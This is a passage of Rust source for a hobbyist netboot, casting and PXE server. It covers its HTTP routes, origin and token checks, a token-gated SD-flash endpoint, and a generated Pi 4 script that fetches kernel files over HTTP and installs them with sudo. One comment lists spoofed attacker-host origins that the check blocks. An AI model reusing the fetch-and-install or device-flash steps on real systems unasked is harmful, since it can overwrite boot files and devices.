    if b.len() == 12 && &b[..11] == b"/dev/mmcblk" && b[11].is_ascii_digit() {
        return true;
    }
    false
}

fn parse_authority_host_port(authority: &str, default_port: u16) -> Option<(String, u16)> {
    if authority.is_empty()
        || authority.len() > 160
        || authority
            .bytes()
            .any(|b| b <= 0x20 || b == b'/' || b == b'?' || b == b'#' || b == b'@')
    {
        return None;
    }
    if let Some(rest) = authority.strip_prefix('[') {
        let (host, after) = rest.split_once(']')?;
        let port = if after.is_empty() {
            default_port
        } else {
            let p_str = after.strip_prefix(':')?;
            let p = p_str.parse::<u16>().ok()?;
            if p == 0 {
                return None;
            }
            p
        };
        return Some((format!("[{}]", host.to_ascii_lowercase()), port));
    }
    if let Some((h, p_str)) = authority.rsplit_once(':') {
        if h.is_empty() || h.contains(':') {
            return None;
        }
        let p = p_str.parse::<u16>().ok()?;
        if p == 0 {
            return None;
        }
        Some((h.to_ascii_lowercase(), p))
    } else {
        Some((authority.to_ascii_lowercase(), default_port))
    }
}

fn parse_origin_host_port(origin: &str) -> Option<(String, u16)> {
    let (default_port, authority) = if let Some(rest) = origin.strip_prefix("http://") {
        (80u16, rest)
    } else {
        let rest = origin.strip_prefix("https://")?;
        (443u16, rest)
    };
    parse_authority_host_port(authority, default_port)
}

fn constant_time_str_eq(a: &str, b: &str) -> bool {
    let ab = a.as_bytes();
    let bb = b.as_bytes();
    if ab.len() != bb.len() || ab.is_empty() {
        return false;
    }
    let mut diff = 0u8;
    for (&x, &y) in ab.iter().zip(bb.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

/// `AYE-AUDIT-14` + Wave-0 strict Origin parsing:
/// - Rejects missing or duplicate `Origin` headers on mutating requests.
/// - Rejects `Sec-Fetch-Site` unless `same-origin`.
/// - Parses exact `host` and `port` (blocking prefix bypasses like `http://localhost.evil.com:8432`
///   or `http://127.0.0.1.evil.com:8432` and wrong-port loopback origins).
pub fn is_same_origin_post_allowed(req: &str, host_header: &str) -> bool {
    let Some((exp_host, exp_port)) = parse_authority_host_port(host_header.trim(), 80) else {
        return false;
    };
    let mut origin_val: Option<&str> = None;
    for line in req.lines().skip(1) {
        if line.trim().is_empty() {
            break;
        }
        if let Some((k, v)) = line.split_once(':') {
            let key = k.trim().to_ascii_lowercase();
            let val = v.trim();
            if key == "sec-fetch-site" && !val.eq_ignore_ascii_case("same-origin") {
                return false;
            }
            if key == "origin" {
                if origin_val.is_some() || val.is_empty() {
                    return false;
                }
                origin_val = Some(val);
            }
        }
    }
    let Some(origin) = origin_val else {
        return false;
    };
    let Some((orig_host, orig_port)) = parse_origin_host_port(origin) else {
        return false;
    };
    if orig_port != exp_port {
        return false;
    }
    orig_host == exp_host
        || orig_host == "127.0.0.1"
        || orig_host == "localhost"
        || orig_host == "[::1]"
}

/// Verify constant-time Bearer / `X-AyeOS-Token` session token on mutating HTTP routes.
pub fn verify_oxicast_session_auth(req: &str, expected_token: &str) -> bool {
    if expected_token.len() < 16 {
        return false;
    }
    for line in req.lines().skip(1) {
        if line.trim().is_empty() {
            break;
        }
        if let Some((k, v)) = line.split_once(':') {
            let key = k.trim().to_ascii_lowercase();
            let val = v.trim();
            if key == "authorization" {
                if let Some(tok) = val
                    .strip_prefix("Bearer ")
                    .or_else(|| val.strip_prefix("bearer "))
                {
                    return constant_time_str_eq(tok.trim(), expected_token);
                }
            } else if key == "x-ayeos-token" {
                return constant_time_str_eq(val, expected_token);
            }
        }
    }
    false
}

/// Default bind host for the OxiCast HTTP/TFTP daemon (`127.0.0.1` loopback by default;
/// set `AYEOS_OXICAST_BIND=0.0.0.0` or pass `--allow-lan` / `--bind` for LAN opt-in).
pub fn default_oxicast_bind_host() -> String {
    std::env::var("AYEOS_OXICAST_BIND")
        .ok()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "127.0.0.1".to_string())
}

fn verify_flash_cap_header(req: &str) -> bool {
    let Ok(expected) = std::env::var("AYEOS_ALLOW_PXE_FLASH_TOKEN") else {
        return false; // Fail-closed by default (AYE-AUDIT-12)
    };
    if expected.len() < 16 {
        return false;
    }
    for line in req.lines().skip(1) {
        if line.trim().is_empty() {
            break;
        }
        if let Some((k, v)) = line.split_once(':') {
            if k.trim().eq_ignore_ascii_case("x-ayeos-flash-cap") {
                let provided = v.trim().as_bytes();
                let exp_b = expected.as_bytes();
                if provided.len() != exp_b.len() {
                    return false;
                }
                let mut diff = 0u8;
                for (&a, &b) in provided.iter().zip(exp_b.iter()) {
                    diff |= a ^ b;
                }
                return diff == 0;
            }
        }
    }
    false
}

/// Handle a single HTTP connection on the AyeOS × OxiCast × iPXE server (`:8432`).
pub fn handle_ayeos_oxicast_http(
    mut stream: TcpStream,
    state: &Arc<Mutex<AyeosOxicastState>>,
    default_host_port: &str,
) {
    let _ = stream.set_read_timeout(Some(Duration::from_secs(3)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
    let mut buf = [0u8; 8192];
    let n = match stream.read(&mut buf) {
        Ok(n) if n > 0 => n,
        _ => return,
    };
    let req = String::from_utf8_lossy(&buf[..n]);
    let mut lines = req.lines();
    let first_line = lines.next().unwrap_or("");
    let mut parts = first_line.split_whitespace();
    let method = parts.next().unwrap_or("GET");
    let raw_path = parts.next().unwrap_or("/");
    let path = raw_path.split('?').next().unwrap_or("/");

    // Extract & strictly sanitize Host header (AYE-AUDIT-13)
    let mut host_header = sanitize_host_header(default_host_port, "127.0.0.1:8432");
    for line in lines {
        if let Some(rest) = line.strip_prefix("Host:").or_else(|| line.strip_prefix("host:")) {
            host_header = sanitize_host_header(rest, &host_header);
            break;
        }
    }

    let body_sep = req.find("\r\n\r\n").map(|i| i + 4).or_else(|| req.find("\n\n").map(|i| i + 2));
    let body = body_sep.map(|i| req[i..].trim()).unwrap_or("");

    // Block cross-site CSRF AND unauthenticated calls on ALL mutating POST routes
    if method == "POST" {
        if !is_same_origin_post_allowed(&req, &host_header) {
            let err = "{\"ok\":false,\"error\":\"cross_origin_csrf_blocked_AYE_AUDIT_14\"}";
            let resp = format!(
                "HTTP/1.1 403 Forbidden\r\nContent-Type: application/json\r\n{SEC_HDRS}Cache-Control: no-store\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{err}",
                err.len()
            );
            let _ = stream.write_all(resp.as_bytes());
            return;
        }
        let expected_token = state
            .lock()
            .map(|g| g.session_token.clone())
            .unwrap_or_default();
        if !verify_oxicast_session_auth(&req, &expected_token) {
            let err = "{\"ok\":false,\"error\":\"bearer_session_token_required\"}";
            let resp = format!(
                "HTTP/1.1 401 Unauthorized\r\nContent-Type: application/json\r\nWWW-Authenticate: Bearer realm=\"ayeos-oxicast\"\r\n{SEC_HDRS}Cache-Control: no-store\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{err}",
                err.len()
            );
            let _ = stream.write_all(resp.as_bytes());
            return;
        }
    }

    match (method, path) {
        ("GET", "/") | ("GET", "/oxicast") => {
            let html = {
                let Ok(mut guard) = state.lock() else { return };
                guard.step_harmonic_telemetry();
                render_ayeos_oxicast_html(&guard)
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n{SEC_HDRS}Cache-Control: no-store\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                html.len(),
                html
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/desktop") => {
            let desk_arc = state.lock().ok().map(|g| Arc::clone(&g.desktop));
            let Some(desk_arc) = desk_arc else { return };
            let Ok(guard) = desk_arc.lock() else { return };
            let html = render_ayeos_desktop_html(&guard);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                html.len(),
                html
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/api/desktop/state") => {
            let desk_arc = state.lock().ok().map(|g| Arc::clone(&g.desktop));
            let Some(desk_arc) = desk_arc else { return };
            let Ok(guard) = desk_arc.lock() else { return };
            let json = build_ayeos_desktop_json(&guard);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nX-Content-Type-Options: nosniff\r\nX-Frame-Options: DENY\r\nReferrer-Policy: no-referrer\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("POST", "/api/desktop/presence") => {
            let desk_arc = state.lock().ok().map(|g| Arc::clone(&g.desktop));
            let Some(desk_arc) = desk_arc else { return };
            let Ok(mut guard) = desk_arc.lock() else { return };
            guard.set_presence(PresenceLocation::from_name(body));
            let json = build_ayeos_desktop_json(&guard);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("POST", "/api/desktop/focus") => {
            let desk_arc = state.lock().ok().map(|g| Arc::clone(&g.desktop));
            let Some(desk_arc) = desk_arc else { return };
            let Ok(mut guard) = desk_arc.lock() else { return };
            if let Ok(pane_id) = body.trim().parse::<u32>() {
                guard.focus_and_pull_pane(pane_id);
            }
            let json = build_ayeos_desktop_json(&guard);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("POST", "/api/desktop/hotpatch") => {
            let desk_arc = state.lock().ok().map(|g| Arc::clone(&g.desktop));
            let Some(desk_arc) = desk_arc else { return };
            let Ok(mut guard) = desk_arc.lock() else { return };
            let (pane_id, sym) = if let Some((id_str, s)) = body.split_once(':') {
                (id_str.trim().parse::<u32>().unwrap_or(3), s.trim())
            } else {
                (3, body.trim())
            };
            let _ = guard.hotpatch_guest_assembly(pane_id, sym);
            let json = build_ayeos_desktop_json(&guard);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/oxicast/rx") => {
            let html = {
                let Ok(guard) = state.lock() else { return };
                render_universal_rx_html(&guard)
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                html.len(),
                html
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/api/oxicast/receivers") => {
            let json = build_universal_receivers_json(&host_header);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nX-Content-Type-Options: nosniff\r\nX-Frame-Options: DENY\r\nReferrer-Policy: no-referrer\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/api/oxicast/state") | ("GET", "/api/oxicast/telemetry") => {
            let json = {
                let Ok(mut guard) = state.lock() else { return };
                guard.step_harmonic_telemetry();
                build_ayeos_oxicast_json(&guard)
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nX-Content-Type-Options: nosniff\r\nX-Frame-Options: DENY\r\nReferrer-Policy: no-referrer\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("POST", "/api/oxicast/cast") => {
            let (title, md) = if let Some((t, b)) = body.split_once('\n') {
                (t.trim().to_string(), b.trim().to_string())
            } else {
                ("🌸 AyeOS Cast".to_string(), body.to_string())
            };
            let json = {
                let Ok(mut guard) = state.lock() else { return };
                if !title.is_empty() {
                    guard.markdown_title = title;
                }
                if !md.is_empty() {
                    guard.markdown_body = md;
                }
                guard.markdown_seq = guard.markdown_seq.wrapping_add(1);
                let _ = paint_frame_to_hardware_fb0(&guard);
                build_ayeos_oxicast_json(&guard)
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("POST", "/api/oxicast/preset") => {
            let json = {
                let Ok(mut guard) = state.lock() else { return };
                let name = body.trim();
                if !name.is_empty() {
                    guard.preset = MobilePhoenixPreset::from_name(name);
                    guard.preset_name = name.to_string();
                }
                build_ayeos_oxicast_json(&guard)
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/api/oxicast/stream.wav") => {
            let preset = state
                .lock()
                .map(|g| g.preset)
                .unwrap_or_else(|_| MobilePhoenixPreset::velvet_sanctuary());
            let (wav, _eight_a, _hash) = synthesize_on_device_phoenix_chord(432, 3000, &preset);
            let resp_hdr = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: audio/wav\r\nContent-Length: {}\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n",
                wav.len()
            );
            let _ = stream.write_all(resp_hdr.as_bytes());
            let _ = stream.write_all(&wav);
        }
        ("GET", "/api/oxicast/stream24.wav") => {
            let preset = state
                .lock()
                .map(|g| g.preset)
                .unwrap_or_else(|_| MobilePhoenixPreset::velvet_sanctuary());
            let (wav16, _eight_a, _hash) = synthesize_on_device_phoenix_chord(432, 1000, &preset);
            // Extract 16-bit PCM after 44-byte RIFF header and upsample via Babbage Cubic Stepper (2x -> 96kHz 24-bit)
            let mut pcm_i16 = Vec::new();
            if wav16.len() > 44 {
                for pair in wav16[44..].chunks_exact(2) {
                    pcm_i16.push(i16::from_le_bytes([pair[0], pair[1]]));
                }
            }
            let s24 = upsample_stereo_babbage_cubic_s24le(&pcm_i16, 2);
            let wav24 = encode_wav_s24le(&s24, 96_000, 2);
            let resp_hdr = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: audio/wav\r\nContent-Length: {}\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n",
                wav24.len()
            );
            let _ = stream.write_all(resp_hdr.as_bytes());
            let _ = stream.write_all(&wav24);
        }
        ("POST", "/api/ayeos/flash-pxe-sd") => {
            let dev = if body.trim().is_empty() { "/dev/sda" } else { body.trim() };
            let (status_line, json) = if !verify_flash_cap_header(&req) {
                (
                    "403 Forbidden",
                    "{\"ok\":false,\"error\":\"flash_capability_token_required_AYE_AUDIT_12\"}".to_string(),
                )
            } else if !is_valid_sd_block_device(dev) {
                (
                    "400 Bad Request",
                    format!(
                        "{{\"ok\":false,\"device\":\"{}\",\"error\":\"invalid_sd_block_device_AYE_AUDIT_12\"}}",
                        json_escape_str(dev)
                    ),
                )
            } else {
                let status = std::process::Command::new("/home/hue/8b-is/oxicast/oxicast-pi/flash-pxe-eeprom-sdcard.sh")
                    .arg("--")
                    .arg(dev)
                    .output();
                let out_json = match status {
                    Ok(out) if out.status.success() => {
                        format!("{{\"ok\":true,\"device\":\"{}\",\"mode\":\"BOOT_ORDER=0xf241\"}}", json_escape_str(dev))
                    }
                    Ok(out) => {
                        let msg = String::from_utf8_lossy(&out.stdout);
                        let line = msg.lines().last().unwrap_or("No SD card medium detected in /dev/sda");
                        format!("{{\"ok\":false,\"device\":\"{}\",\"error\":\"{}\"}}", json_escape_str(dev), json_escape_str(line))
                    }
                    Err(e) => {
                        format!("{{\"ok\":false,\"error\":\"{}\"}}", json_escape_str(&e.to_string()))
                    }
                };
                ("200 OK", out_json)
            };
            let resp = format!(
                "HTTP/1.1 {status_line}\r\nContent-Type: application/json\r\n{SEC_HDRS}Content-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/api/memnet/state") | ("GET", "/api/memnet/nodes") | ("GET", "/api/memnet/leases") => {
            let fabric_arc = state.lock().ok().map(|g| Arc::clone(&g.memnet_fabric));
            let Some(fabric_arc) = fabric_arc else { return };
            let Ok(guard) = fabric_arc.lock() else { return };
            let json = build_memnet_fabric_json(&guard);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nX-Content-Type-Options: nosniff\r\nX-Frame-Options: DENY\r\nReferrer-Policy: no-referrer\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", "/api/memnet/resolve") => {
            let query_domain = raw_path
                .split_once("q=")
                .map(|(_, v)| v.split('&').next().unwrap_or("boot.ayeos"))
                .unwrap_or("boot.ayeos");
            let fabric_arc = state.lock().ok().map(|g| Arc::clone(&g.memnet_fabric));
            let Some(fabric_arc) = fabric_arc else { return };
            let Ok(mut guard) = fabric_arc.lock() else { return };
            let json = if let Some((ip, txt, score_q10)) = guard.resolve_memnet_domain(query_domain) {
                format!(
                    "{{\"ok\":true,\"query\":\"{}\",\"ip\":\"{}.{}.{}.{}\",\"score_pq\":\"{}/1024\",\"txt\":\"{}\"}}",
                    json_escape_str(query_domain),
                    ip[0],
                    ip[1],
                    ip[2],
                    ip[3],
                    score_q10,
                    json_escape_str(&txt)
                )
            } else {
                format!(
                    "{{\"ok\":false,\"query\":\"{}\",\"error\":\"outside_memnet_zone\"}}",
                    json_escape_str(query_domain)
                )
            };
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nX-Content-Type-Options: nosniff\r\nX-Frame-Options: DENY\r\nReferrer-Policy: no-referrer\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("POST", "/api/memnet/register") => {
            // Peer node registration: body format `host=<ip>&port=<port>&expr=geo:... + role:... + tags:...`
            let fabric_arc = state.lock().ok().map(|g| Arc::clone(&g.memnet_fabric));
            let Some(fabric_arc) = fabric_arc else { return };
            let Ok(mut guard) = fabric_arc.lock() else { return };
            let peer_ip = stream
                .peer_addr()
                .map(|a| a.ip().to_string())
                .unwrap_or_else(|_| "127.0.0.1".to_string());
            let addr = if body.contains("role:") {
                MemnetAddress::parse(body)
            } else {
                MemnetAddress::parse("geo:sanctuary + role:ayeos.tv.peer + tags:oxicast,phoenix,ipxe,memnet")
            };
            let new_node = MemnetNode {
                address: addr,
                host: peer_ip,
                port: AYEOS_OXICAST_PORT,
                alive: true,
            };
            if let Some(ex) = guard.nodes.iter_mut().find(|n| n.host == new_node.host) {
                *ex = new_node;
            } else if guard.nodes.len() < MAX_MEMNET_REGISTERED_NODES {
                guard.nodes.push(new_node);
            }
            let json = build_memnet_fabric_json(&guard);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                json.len(),
                json
            );
            let _ = stream.write_all(resp.as_bytes());
        }
        ("GET", p) if p.starts_with("/boot/") || p == "/autoexec.ipxe" || p == "/ayeos.ipxe" => {
            let netboot_dir = state
                .lock()
                .map(|s| s.netboot_dir.clone())
                .unwrap_or_else(|_| detect_default_netboot_dir());
            if let Some(bytes) = resolve_netboot_artifact(p, &host_header, &netboot_dir) {
                if let Ok(mut guard) = state.lock() {
                    guard.ipxe_boots_served = guard.ipxe_boots_served.wrapping_add(1);
                }
                let ctype = if p.ends_with(".ipxe") || p.ends_with(".txt") || p.ends_with(".sh") {
                    "text/plain; charset=utf-8"
                } else {
                    "application/octet-stream"
                };
                let hdr = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    bytes.len()
                );
                let _ = stream.write_all(hdr.as_bytes());
                let _ = stream.write_all(&bytes);
            } else {
                let _ = stream.write_all(
                    b"HTTP/1.1 404 Not Found\r\nContent-Length: 9\r\nConnection: close\r\n\r\nNot Found",
                );
            }
        }
        _ => {
            let _ = stream.write_all(
                b"HTTP/1.1 404 Not Found\r\nContent-Length: 9\r\nConnection: close\r\n\r\nNot Found",
            );
        }
    }
}

/// Build a hardware-guarded Ethernet-flash script (`/boot/flash-ayeos-pi4.sh`) for Raspberry Pi 4
/// (`BCM2711`). Refuses to flash if running on a Raspberry Pi 5 (`BCM2712` / `Raspberry Pi 5`).
pub fn build_flash_ayeos_pi4_script(host_with_port: &str) -> String {
    format!(
        "#!/usr/bin/env bash\n\
set -euo pipefail\n\
MODEL=\"$(tr -d '\\0' </proc/device-tree/model 2>/dev/null || echo unknown)\"\n\
if echo \"$MODEL\" | grep -qi 'Raspberry Pi 5'; then\n\
  echo \"[GUARD] Refusing bare-metal BCM2711 kernel8.img write onto $MODEL (BCM2712).\" >&2\n\
  exit 1\n\
fi\n\
BOOT_DIR=\"/boot/firmware\"\n\
[ -d \"$BOOT_DIR\" ] || BOOT_DIR=\"/boot\"\n\
BACKUP_DIR=\"${{BOOT_DIR}}.ayeos-bak-$(date +%s)\"\n\
sudo mkdir -p \"$BACKUP_DIR\"\n\
for f in kernel8.img config.txt cmdline.txt; do\n\
  [ -f \"$BOOT_DIR/$f\" ] && sudo cp -a \"$BOOT_DIR/$f\" \"$BACKUP_DIR/$f\"\n\
done\n\
TMP_DIR=\"$(mktemp -d)\"\n\
trap 'rm -rf \"$TMP_DIR\"' EXIT\n\
curl -fsSL \"http://{host_with_port}/boot/kernel8.img\" -o \"$TMP_DIR/kernel8.img\"\n\
curl -fsSL \"http://{host_with_port}/boot/config.txt\" -o \"$TMP_DIR/config.txt\"\n\
curl -fsSL \"http://{host_with_port}/boot/cmdline.txt\" -o \"$TMP_DIR/cmdline.txt\"\n\
sudo install -m 0644 \"$TMP_DIR/kernel8.img\" \"$BOOT_DIR/kernel8.img\"\n\
sudo install -m 0644 \"$TMP_DIR/config.txt\" \"$BOOT_DIR/config.txt\"\n\
sudo install -m 0644 \"$TMP_DIR/cmdline.txt\" \"$BOOT_DIR/cmdline.txt\"\n\
sync\n\
echo \"[OK] Installed AyeOS bare-metal Pi 4 (BCM2711) image from http://{host_with_port}/boot/ (backup at $BACKUP_DIR).\"\n"
    )
}

/// Configuration for `run_ayeos_sanctuary_daemon_with_config`.
#[derive(Clone, Debug)]
pub struct SanctuaryRunConfig {
    pub bind_host: String,
    pub port: u16,
    pub peer_mother: Option<String>,
    pub proxy_dhcp_only: bool,
    pub netboot_dir: Option<PathBuf>,
    pub mother_ip: Option<[u8; 4]>,
    pub enable_fb0: bool,
}

impl Default for SanctuaryRunConfig {
    fn default() -> Self {
        Self {
            bind_host: default_oxicast_bind_host(),
            port: AYEOS_OXICAST_PORT,
            peer_mother: None,
            proxy_dhcp_only: false,
            netboot_dir: None,
            mother_ip: None,
            enable_fb0: true,
        }
    }
}

/// Start the full **AyeOS × OxiCast × PhoeniX Sanctuary & Peer-to-Peer iPXE/TFTP Server**
/// using default settings (`127.0.0.1` loopback by default; override with `AYEOS_OXICAST_BIND`
/// or `SanctuaryRunConfig.bind_host`).
pub fn run_ayeos_sanctuary_daemon(port: u16, peer_mother: Option<String>) {
    run_ayeos_sanctuary_daemon_with_config(SanctuaryRunConfig {
        port,
        peer_mother,
        ..SanctuaryRunConfig::default()
    });
}

/// Start the **AyeOS × OxiCast × PhoeniX Sanctuary & Diskless PXE/TFTP Mother Node**
/// with explicit bind address / ProxyDHCP / netboot / framebuffer options.
pub fn run_ayeos_sanctuary_daemon_with_config(cfg: SanctuaryRunConfig) {
    let port = cfg.port;
    let bind_host = if cfg.bind_host.trim().is_empty() {
        "127.0.0.1".to_string()
    } else {
        cfg.bind_host.trim().to_string()
    };
    let mut initial = AyeosOxicastState::default();
    if let Some(peer) = cfg.peer_mother {
        initial.peer_mother_host = peer;
    }
    if let Some(dir) = cfg.netboot_dir {
        initial.netboot_dir = dir;
    }
    let local_ip = cfg.mother_ip.unwrap_or_else(detect_local_ipv4);
    let mode = if cfg.proxy_dhcp_only {
        DhcpChannelMode::PureProxyDhcpNoIp
    } else {
        DhcpChannelMode::ProxyPxeAndOpportunistic
    };
    initial.memnet_fabric = Arc::new(Mutex::new(MemnetFabricBackend::new(local_ip, port, mode)));
    let fabric_arc = Arc::clone(&initial.memnet_fabric);
    let local_ip_str = format!(
        "{}.{}.{}.{}",
        local_ip[0], local_ip[1], local_ip[2], local_ip[3]
    );
    if cfg.enable_fb0 {
        let _ = paint_frame_to_hardware_fb0(&initial);
    }

    let state = Arc::new(Mutex::new(initial));
    let default_host_port = if bind_host == "127.0.0.1" {
        format!("127.0.0.1:{port}")
    } else {
        format!("{local_ip_str}:{port}")
    };

    // 0. Spawn MEMNET-backed DNS (`127.0.0.1:53/:8053` by default) + DHCP / ProxyDHCP / PXE / iPXE
    spawn_memnet_dns_and_dhcp_daemons(fabric_arc);

    // 1. Spawn TFTP Netboot server (`bind_host:69` / `:6969`, bounded concurrency)
    spawn_ayeos_tftp_server_on(
        Arc::clone(&state),
        default_host_port.clone(),
        bind_host.clone(),
    );

    // 2. Spawn .8a (8a∞) UDP broadcaster + optional /dev/fb0 HDMI screen refresher
    let state_bg = Arc::clone(&state);
    let enable_fb0 = cfg.enable_fb0;
    let allow_lan_bcast = bind_host != "127.0.0.1" && bind_host != "::1";
    std::thread::spawn(move || {
        let udp = UdpSocket::bind("0.0.0.0:0").ok();
        if allow_lan_bcast {
            if let Some(ref s) = udp {
                let _ = s.set_broadcast(true);
            }
        }
        let mut tick: u64 = 0;
        loop {
            if let Ok(mut guard) = state_bg.lock() {
                guard.step_harmonic_telemetry();
                let pkt = guard.build_eight_a_udp_frame();
                if let Some(ref s) = udp {
                    let _ = s.send_to(&pkt, ("127.0.0.1", port));
                    if allow_lan_bcast {
                        let _ = s.send_to(&pkt, ("255.255.255.255", port));
                        let _ = s.send_to(&pkt, ("255.255.255.255", 8888));
                    }
                }
                if enable_fb0 && tick % 4 == 0 {
                    let _ = paint_frame_to_hardware_fb0(&guard);
                }
            }
            tick = tick.wrapping_add(1);
            std::thread::sleep(Duration::from_millis(250));
        }
    });

    // 3. Bind TCP HTTP OxiCast + iPXE server (`127.0.0.1` by default, bounded concurrency)
    let bind_addr = format!("{bind_host}:{port}");
    let Ok(listener) = TcpListener::bind(&bind_addr) else {
        eprintln!("[ayeos-sanctuary] could not bind {bind_addr}");
        return;
    };
    println!(
        "[ayeOS Sanctuary] OxiCast TV + PhoeniX 384kHz + Diskless iPXE Server live on http://{bind_addr}/oxicast (mother={local_ip_str}, proxy_dhcp_only={}, max_conns={MAX_CONCURRENT_HTTP_CONNS})",
        cfg.proxy_dhcp_only
    );
    println!(
        "[ayeOS iPXE Mesh] Chainload URL: http://{bind_addr}/boot/ayeos.ipxe | Pi4 Flash Script: http://{bind_addr}/boot/flash-ayeos-pi4.sh"
    );

    let _ = SystemTime::now().duration_since(UNIX_EPOCH);
    let _ = encode_wav_i16(&[], 48_000, 2);

    let active_http_conns = Arc::new(AtomicUsize::new(0));
    for mut stream in listener.incoming().flatten() {
        let Some(slot_guard) = try_acquire_slot(&active_http_conns, MAX_CONCURRENT_HTTP_CONNS) else {
            let _ = stream.write_all(
                b"HTTP/1.1 503 Service Unavailable\r\nContent-Type: application/json\r\nContent-Length: 31\r\nConnection: close\r\n\r\n{\"ok\":false,\"error\":\"too_busy\"}",
            );
            continue;
        };
        let st = Arc::clone(&state);
        let hp = default_host_port.clone();
        std::thread::spawn(move || {
            let _slot = slot_guard;
            handle_ayeos_oxicast_http(stream, &st, &hp);
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn assert_no_float_tokens(text: &str) {
        let bytes = text.as_bytes();
        for i in 1..bytes.len().saturating_sub(1) {
            if bytes[i] == b'.' && bytes[i - 1].is_ascii_digit() && bytes[i + 1].is_ascii_digit() {
                // Allow IPv4 addresses like 127.0.0.1 or HTTP/1.1
                let start = i.saturating_sub(12);
                let end = (i + 12).min(bytes.len());
                let window = String::from_utf8_lossy(&bytes[start..end]);
                if !window.contains("HTTP/1.1")
                    && !window.contains("127.0.0.1")
                    && !window.contains("0.0.0.0")
                {
                    panic!("Float literal token detected in window: {window}");
                }
            }
        }
    }

    #[test]
    fn ayeos_oxicast_html_and_json_contain_zero_floats() {
        let mut st = AyeosOxicastState::default();
        st.step_harmonic_telemetry();
        let json = build_ayeos_oxicast_json(&st);
        let html = render_ayeos_oxicast_html(&st);
        assert_no_float_tokens(&json);
        assert_no_float_tokens(&html);
        assert!(json.contains("\"babbage_additions_per_sample\":3"));
        assert!(html.contains("ayeOS × OxiCast × PhoeniX TV Sanctuary"));
    }

    #[test]
    fn babbage_cubic_stepper_upsamples_exact_8x_without_floats() {
        let out = crate::phoenix_audio::step_babbage_cubic_8x_i32(1000, 2000, 4000, 8000);
        // At u = 0, P(0) must equal p1 (2000)
        assert_eq!(out[0], 2000);
        assert!(out[4] > 2000 && out[4] < 4000);
    }

    #[test]
    fn ipxe_and_tftp_rrq_packets_roundtrip_cleanly() {
        let ipxe = build_ayeos_ipxe_script("oxicast.local:8432");
        assert!(ipxe.starts_with("#!ipxe\n"));
        assert!(ipxe.contains("http://oxicast.local:8432/boot/ayeos-initramfs.cpio"));

        // Construct RFC 1350 RRQ packet for "config.txt" in "octet" mode
        let mut rrq = Vec::new();
        rrq.extend_from_slice(&TFTP_OP_RRQ.to_be_bytes());
        rrq.extend_from_slice(b"config.txt\0octet\0");
        let parsed = parse_tftp_rrq(&rrq).expect("valid RRQ");
        assert_eq!(parsed.0, "config.txt");
        assert_eq!(parsed.1, "octet");
    }

    #[test]
    fn fb0_renderer_paints_36_spectrum_bars_and_bitmap_glyphs() {
        let st = AyeosOxicastState::default();
        let buf = render_oxicast_fb0_frame(&st, 320, 240);
